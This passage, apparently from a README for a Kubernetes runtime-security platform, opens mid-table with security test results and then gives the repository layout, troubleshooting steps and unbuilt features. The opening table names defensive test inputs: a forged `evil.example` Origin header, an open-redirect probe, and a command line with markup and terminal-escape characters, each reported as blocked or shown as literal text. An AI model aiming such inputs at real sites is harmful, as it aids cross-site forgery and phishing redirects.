| Six wrong passwords for one email | The sixth was refused as "too many attempts" without checking the password; the right password worked again after the window |
| A viewer opens the users page and calls `/api/admin/users` | The calm 404 page and a plain 404 from the API; nothing about users in either |
| A session cookie copied, then sign out, then the cookie reused | Redirected to sign-in |
| An admin disables a viewer who is signed in | The viewer's next request was refused |
| Sign-in and an admin change with `Origin: https://evil.example` | 403 for both (the unit tests also check that nothing is recorded) |
| Sign in with `?next=//evil.example` | Landed on `/app/incidents` |
| Read API stopped while the incidents page is open | "Could not load this right now", the live dot went offline, polling kept retrying and the page recovered when the API came back |
| A wrong (well-formed) `API_READ_KEY` in the web app | A loud `CONFIGURATION ERROR` line in the server log, the calm message in the page, a generic 503 from `/api/incidents`, and neither key in any response or log |
| The hostile-command-line incident (markup, ESC[2J, U+202E, U+200B) | Shown as literal text on the list, story, graph and text tree; no script ran and no CSP violation was reported |
| Production client bundle searched for the API key and the API's address | Not found |

## Repository layout

```
packages/shared/      schemas, normalize(), config parser, stream names, workload and detection types
packages/detection/   the rule engine: plain objects in, detections out (no Redis, Postgres or Kubernetes)
packages/correlation/ Phase 3 pure logic: sessions, process trees, scoring, explanations, sanitiser; fixtures
services/ingest/      the HTTP API (app.ts builds it, server.ts listens)
services/worker/      consumer loop, reclaim, enrichment, detection, rule hot reload, backfill
services/k8s-watcher/ informers, owner resolution, workload store, configuration checks, emitter
services/correlator/  queue, advisory lock, per-pod transactions, scoring hot reload
services/api/         the read API (GET only)
apps/web/             the dashboard (Next.js): app/ pages and route handlers, components/, lib/ (API client, auth,
                      layout and scoring helpers), styles/tokens.css, proxy.ts, server.ts, tests/unit and tests/e2e
tools/simulator/      the scenarios (Phase 3: kill-chain, benign-noise, two-pods, pid-reuse, late-bridge) and the CLI
tools/inspect/        events, detections, workloads, explain, replay, incidents, incident, tree
tools/correlate-rebuild/ recompute every incident from detections (dry run by default)
tools/users/          users:create, users:list, users:disable
tools/migrate/        the tiny SQL migration runner and db:count
db/migrations/        numbered .sql files (001 events ... 005 emitted_violations; 006 incidents, 007 outcomes, 008 roles, 009 tree detections; 010 web auth)
rules/                detections.yaml, suppressions.yaml and scoring.yaml
k8s/                  kind cluster, namespaces, demo workloads, the watcher's RBAC
scripts/              dev.mjs, e2e.sh, e2e-phase2.sh, e2e-phase3.sh, e2e-phase4.sh, loadgen.ts, init-env.sh, k8s-up.sh, k8s-down.sh, watcher-kubeconfig.sh
```

Services and tools import from the packages; the rebuild tool and tests also reuse the
correlator's store. Only the k8s watcher imports the Kubernetes client: the correlator and the
API hold no cluster credentials.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| `permission denied` talking to Docker | Log out and back in after being added to the `docker` group |
| `node`, `kind` or `kubectl: command not found` in a new terminal | Open a new terminal after logging in again; check `~/.bashrc` loads nvm and `~/.profile` adds `~/.local/bin` |
| `port is already allocated` | Something uses 6379 or 5433. Find it with `sudo ss -ltnp`, or change the host port in `docker-compose.yml` and `.env` |
| `Invalid configuration ...` on startup | The message names the variable; fix it in `.env` (`npm run env:init` adds missing keys) |
| Postgres rejects the password after you regenerated `.env` | The database volume keeps the first password. `docker compose down -v` (deletes the data) and start again |
| kind fails or pods crash with "too many open files" | Raise the inotify limits (see the kind "known issues" page): `sudo sysctl fs.inotify.max_user_watches=524288 fs.inotify.max_user_instances=512` |
| Pod stuck in `ImagePullBackOff` | `docker pull` the image, then `kind load docker-image <image> --name kubeshield` |
| Watcher logs that the API refused its token | The 8-hour token expired: `npm run k8s:watcher-kubeconfig` |
| An event stays `missing` | Its container ID is unknown to the watcher. Compare `npm run inspect -- workloads` with the event's `container_id` (the first 12 characters after `containerd://`) |
| `owner_kind` is `Node` for some pods | Expected: control-plane static pods are owned by their node |
| Cluster looks broken after a reboot | `npm run k8s:down && npm run k8s:up` |
| Correlator exits: "another correlator ... is already running" | One per database. Stop the other one (`npm run dev` already starts it) |
| Correlator or API: password authentication failed for `ks_correlator` / `ks_api` | Run `npm run db:migrate`: it sets the role passwords from `.env` |
| API answers 401 | Send the key in the `x-api-key` header (never in the URL); it is `API_READ_KEY` in `.env` |
| `correlate:rebuild -- --apply` refuses | A correlator is running against that database; stop it first |
| Dry run shows `processes` or `status` differences | Trees from before migration 009, or no correlator has swept recently. `--apply` refreshes them |
| An incident never appears for an attack | Each detection's outcome says why: `npm run inspect -- incidents --errors`, or check for `skipped_low` (no detection scored 25+) |
| Sign-in always says "Email or password is wrong" although they are right | Open the app at `http://127.0.0.1:3000` exactly (the cookie and the Origin check do not match `localhost`), and check the account with `npm run users:list` |
| The dashboard says "Could not load this right now" | The read API is not running, or the web app has the wrong `API_READ_KEY` (its log then says CONFIGURATION ERROR) |
| `web app: port 3000 is already in use` | Another process holds it; stop it, or set `WEB_PORT` and `WEB_ORIGIN` together |
| Everything is slow or failing | Run `docker compose ps` first. Half of all errors are "the database is not running" |

## Not in Phase 4

Alerts and automated responses (Phase 5; the story page shows a disabled "Respond" button),
real Falco and the platform running inside the cluster (Phase 6). The dashboard pages marked
"soon" (detections, workloads, rules, audit) are not built. Incidents are per pod: an attack that moves
between pods shows up as separate incidents, and the read API has no rate limit. Learning
normal behaviour per workload is not implemented.
